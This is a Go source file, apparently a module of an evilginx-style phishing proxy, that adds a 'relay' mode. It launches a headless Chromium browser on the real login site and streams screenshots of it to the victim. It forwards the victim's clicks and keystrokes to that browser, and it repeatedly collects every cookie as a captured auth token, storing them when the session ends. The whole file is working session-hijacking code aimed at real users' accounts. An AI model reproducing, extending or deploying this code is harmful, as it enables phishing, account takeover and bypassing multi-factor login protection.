package core

import (
"encoding/base64"
"encoding/json"
"fmt"
"io"
"net"
"net/http"
"strings"
"sync"
"time"

"github.com/go-rod/rod"
"github.com/go-rod/rod/lib/input"
"github.com/go-rod/rod/lib/launcher"
"github.com/go-rod/rod/lib/proto"
"github.com/sys/engine/log"
)

type relayInput struct {
T  string  `json:"t"`
X  float64 `json:"x"`
Y  float64 `json:"y"`
B  int     `json:"b"`
DX float64 `json:"dx"`
DY float64 `json:"dy"`
S  string  `json:"s"`
K  string  `json:"k"`
}

type relayBrowser struct {
mu      sync.Mutex
page    *rod.Page
browser *rod.Browser
cleanup func()
}

var (
relayMu       sync.Mutex
relayBrowsers = map[string]*relayBrowser{}
)

const relayGuardAddr = "127.0.0.1:18555"

func (p *HttpProxy) relaySessionFor(r *http.Request, pl *Phishlet) *Session {
if sid := r.URL.Query().Get("sid"); sid != "" {
if s, ok := p.sessions[sid]; ok {
return s
}
}
s, err := NewSession(pl.Name)
if err != nil {
return nil
}
s.RemoteAddr = r.RemoteAddr
s.UserAgent = r.UserAgent()
s.Relay = true
p.sessions[s.Id] = s
return s
}

// serveRelayHTTP returns true if it handled the request.
func (p *HttpProxy) serveRelayHTTP(w http.ResponseWriter, r *http.Request) bool {
if !p.cfg.GetRelay() {
return false
}
host := strings.ToLower(r.Host)
if h, _, err := net.SplitHostPort(host); err == nil {
host = h
}
pl := p.getPhishletByPhishHost(host)
if pl == nil || pl.Relay == nil || !pl.Relay.Enabled {
return false
}
s := p.relaySessionFor(r, pl)
if s == nil {
http.Error(w, "relay session error", 500)
return true
}
switch r.URL.Path {
case "/__relay/stream":
p.relayStream(w, r, s, pl)
case "/__relay/input":
p.relayInput(w, r, s)
case "/__relay/done":
p.relayDone(w, r, s)
default:
if r.URL.Query().Get("sid") == "" {
http.Redirect(w, r, r.URL.Path+"?sid="+s.Id, http.StatusFound)
return true
}
w.Header().Set("Content-Type", "text/html; charset=utf-8")
w.Write([]byte(relayViewerHTML))
}
return true
}

func (p *HttpProxy) relayTargetURL(pl *Phishlet, r *http.Request) string {
if pl.Relay != nil && pl.Relay.Target != "" {
return pl.Relay.Target
}
if orig, ok := p.replaceHostWithOriginal(r.Host); ok {
return "https://" + orig + r.URL.RequestURI()
}
return ""
}

func (p *HttpProxy) ensureRelayBrowser(s *Session, target string) (*relayBrowser, error) {
relayMu.Lock()
defer relayMu.Unlock()
if rb, ok := relayBrowsers[s.Id]; ok {
return rb, nil
}
ensureRelayGuard(relayGuardAddr)
l := launcher.New().
Headless(true).
Proxy("http://" + relayGuardAddr).
Set("no-sandbox").
Set("disable-dev-shm-usage").
Set("window-size", "1280,800")
if ua := s.UserAgent; ua != "" {
l = l.Set("user-agent", ua)
}
u, err := l.Launch()
if err != nil {
return nil, fmt.Errorf("relay: launch chromium: %w", err)
}
b := rod.New().ControlURL(u)
if err := b.Connect(); err != nil {
l.Cleanup()
return nil, fmt.Errorf("relay: connect: %w", err)
}
page, err := b.Page(proto.TargetCreateTarget{URL: "about:blank"})
if err != nil {
b.Close()
l.Cleanup()
return nil, fmt.Errorf("relay: new page: %w", err)
}
if err := page.Navigate(target); err != nil {
log.Warning("relay: navigate %s: %s", target, err)
}
rb := &relayBrowser{page: page, browser: b, cleanup: l.Cleanup}
relayBrowsers[s.Id] = rb
log.Info("relay: session %s browser -> %s", s.Id, target)
return rb, nil
}

func (p *HttpProxy) relayStream(w http.ResponseWriter, r *http.Request, s *Session, pl *Phishlet) {
if s.RelayTarget == "" {
s.RelayTarget = p.relayTargetURL(pl, r)
}
rb, err := p.ensureRelayBrowser(s, s.RelayTarget)
if err != nil {
http.Error(w, err.Error(), 502)
return
}
w.Header().Set("Content-Type", "text/event-stream")
w.Header().Set("Cache-Control", "no-cache")
w.Header().Set("Connection", "keep-alive")
w.Header().Set("X-Accel-Buffering", "no")
fl, _ := w.(http.Flusher)
lastCapture := time.Now()
for {
select {
case <-r.Context().Done():
return
case <-time.After(120 * time.Millisecond):
}
rb.mu.Lock()
img, err := rb.page.Screenshot(false, &proto.PageCaptureScreenshot{
Format:  proto.PageCaptureScreenshotFormatJpeg,
Quality: intPtr(55),
})
rb.mu.Unlock()
if err != nil {
return
}
fmt.Fprintf(w, "data: {\"w\":1280,\"h\":800,\"d\":\"%s\"}\n\n", base64.StdEncoding.EncodeToString(img))
if fl != nil {
fl.Flush()
}
if time.Since(lastCapture) > 2*time.Second {
lastCapture = time.Now()
p.relayCaptureCookies(s, rb)
}
}
}

func (p *HttpProxy) relayInput(w http.ResponseWriter, r *http.Request, s *Session) {
rb, ok := relayBrowsers[s.Id]
if !ok {
http.Error(w, "no browser", 404)
return
}
var ev relayInput
if err := json.NewDecoder(r.Body).Decode(&ev); err != nil {
http.Error(w, "bad json", 400)
return
}
rb.mu.Lock()
defer rb.mu.Unlock()
switch ev.T {
case "move":
_ = rb.page.Mouse.MoveTo(proto.Point{X: ev.X, Y: ev.Y})
case "down":
_ = rb.page.Mouse.MoveTo(proto.Point{X: ev.X, Y: ev.Y})
_ = rb.page.Mouse.Down(mouseBtn(ev.B), 1)
case "up":
_ = rb.page.Mouse.Up(mouseBtn(ev.B), 1)
case "wheel":
_ = proto.InputDispatchMouseEvent{
Type:   proto.InputDispatchMouseEventTypeMouseWheel,
X:      ev.X,
Y:      ev.Y,
DeltaX: ev.DX,
DeltaY: ev.DY,
}.Call(rb.page)
case "text":
_ = rb.page.InsertText(ev.S)
case "key":
if k, ok := keyByName(ev.K); ok {
_ = rb.page.Keyboard.Press(k)
}
}
w.WriteHeader(204)
}

func (p *HttpProxy) relayDone(w http.ResponseWriter, r *http.Request, s *Session) {
rb, ok := relayBrowsers[s.Id]
if !ok {
http.Error(w, "no browser", 404)
return
}
p.relayCaptureCookies(s, rb)
s.IsDone = true
select {
case <-s.DoneSignal:
default:
close(s.DoneSignal)
}
_ = p.db.SetSessionCookieTokens(s.Id, s.CookieTokens)
w.Write([]byte("ok"))
}

func (p *HttpProxy) relayCaptureCookies(s *Session, rb *relayBrowser) {
rb.mu.Lock()
cks, err := rb.page.Cookies([]string{})
rb.mu.Unlock()
if err != nil {
return
}
for _, c := range cks {
exp := time.Unix(int64(c.Expires), 0)
s.AddCookieAuthToken(c.Domain, c.Name, c.Value, c.Path, c.HTTPOnly, exp)
}
if len(cks) > 0 {
log.Info("relay: session %s captured %d cookies", s.Id, len(cks))
}
}

func mouseBtn(b int) proto.InputMouseButton {
switch b {
case 1:
return proto.InputMouseButtonMiddle
case 2:
return proto.InputMouseButtonRight
default:
return proto.InputMouseButtonLeft
}
}

func keyByName(k string) (input.Key, bool) {
switch k {
case "Enter":
return input.Enter, true
case "Tab":
return input.Tab, true
case "Backspace":
return input.Backspace, true
case "Escape":
return input.Escape, true
case "Delete":
return input.Delete, true
case "ArrowUp":
return input.ArrowUp, true
case "ArrowDown":
return input.ArrowDown, true
case "ArrowLeft":
return input.ArrowLeft, true
case "ArrowRight":
return input.ArrowRight, true
case " ":
return input.Space, true
}
return 0, false
}

var _ = io.EOF

func intPtr(i int) *int { return &i }
